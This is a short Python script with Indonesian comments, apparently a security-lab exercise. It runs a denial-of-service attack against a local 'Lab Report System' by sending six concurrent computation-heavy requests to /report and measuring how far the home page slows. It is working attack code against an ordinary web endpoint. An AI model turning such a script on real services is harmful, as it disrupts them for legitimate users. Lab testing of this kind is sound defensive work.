"""
load test sederhana untuk menguji DoS pada target Lab Report System.

cara menjalankan:
pip install requests
python load_test.py

tahapan pengujian:
1. mengukur response time halaman home sebelum serangan
2. mengirim beberapa request berat ke /report secara bersamaan
3. mengukur response time halaman home saat serangan berlangsung
4. membandingkan response time sebelum dan selama serangan
"""

import time
import requests
import concurrent.futures

BASE_URL = "http://127.0.0.1:5000"


def ukur_home():
    """mengukur waktu respons halaman home."""
    start = time.time()
    try:
        r = requests.get(f"{BASE_URL}/", timeout=30)
        elapsed = time.time() - start
        return elapsed, r.status_code
    except requests.exceptions.Timeout:
        return 30.0, "TIMEOUT"


def serangan(n):
    """mengirim satu request dengan beban komputasi tinggi ke halaman /report."""
    start = time.time()
    try:
        requests.get(f"{BASE_URL}/report", params={"n": n}, timeout=60)
    except Exception as e:
        print(f"  [attack thread] error/timeout: {e}")
    return time.time() - start


def main():
    N_ATTACK = 20_000_000     # jumlah angka yang diproses oleh server
    JUMLAH_ATTACKER = 6       # jumlah request yang dikirim secara bersamaan

    print("=" * 50)
    print("1. BASELINE — response time home page (normal)")
    print("=" * 50)
    for i in range(3):
        elapsed, status = ukur_home()
        print(f"  Request {i+1}: {elapsed:.3f} detik (status {status})")

    print()
    print("=" * 50)
    print(f"2. MELANCARKAN SERANGAN — {JUMLAH_ATTACKER} request bersamaan ke /report?n={N_ATTACK}")
    print("=" * 50)

    with concurrent.futures.ThreadPoolExecutor(max_workers=JUMLAH_ATTACKER + 1) as executor:
        # menjalankan semua request serangan secara bersamaan
        attack_futures = [
            executor.submit(serangan, N_ATTACK) for _ in range(JUMLAH_ATTACKER)
        ]

        # memberi jeda singkat agar request serangan mulai diproses
        time.sleep(0.5)

        print("\n3. MENGUKUR response time home page DI TENGAH SERANGAN:")
        for i in range(3):
            elapsed, status = ukur_home()
            print(f"  Request korban {i+1}: {elapsed:.3f} detik (status {status})")

        # menunggu sampai semua request serangan selesai diproses
        hasil_attack = [f.result() for f in attack_futures]

    print()
    print("=" * 50)
    print("RINGKASAN")
    print("=" * 50)
    print(f"Waktu masing-masing request serangan: {[round(t, 2) for t in hasil_attack]} detik")
    print("Bandingkan waktu 'baseline' vs 'korban di tengah serangan' di atas.")
    print("Jika waktu korban jauh lebih lambat (atau TIMEOUT), itu bukti DoS berhasil.")


if __name__ == "__main__":
    main()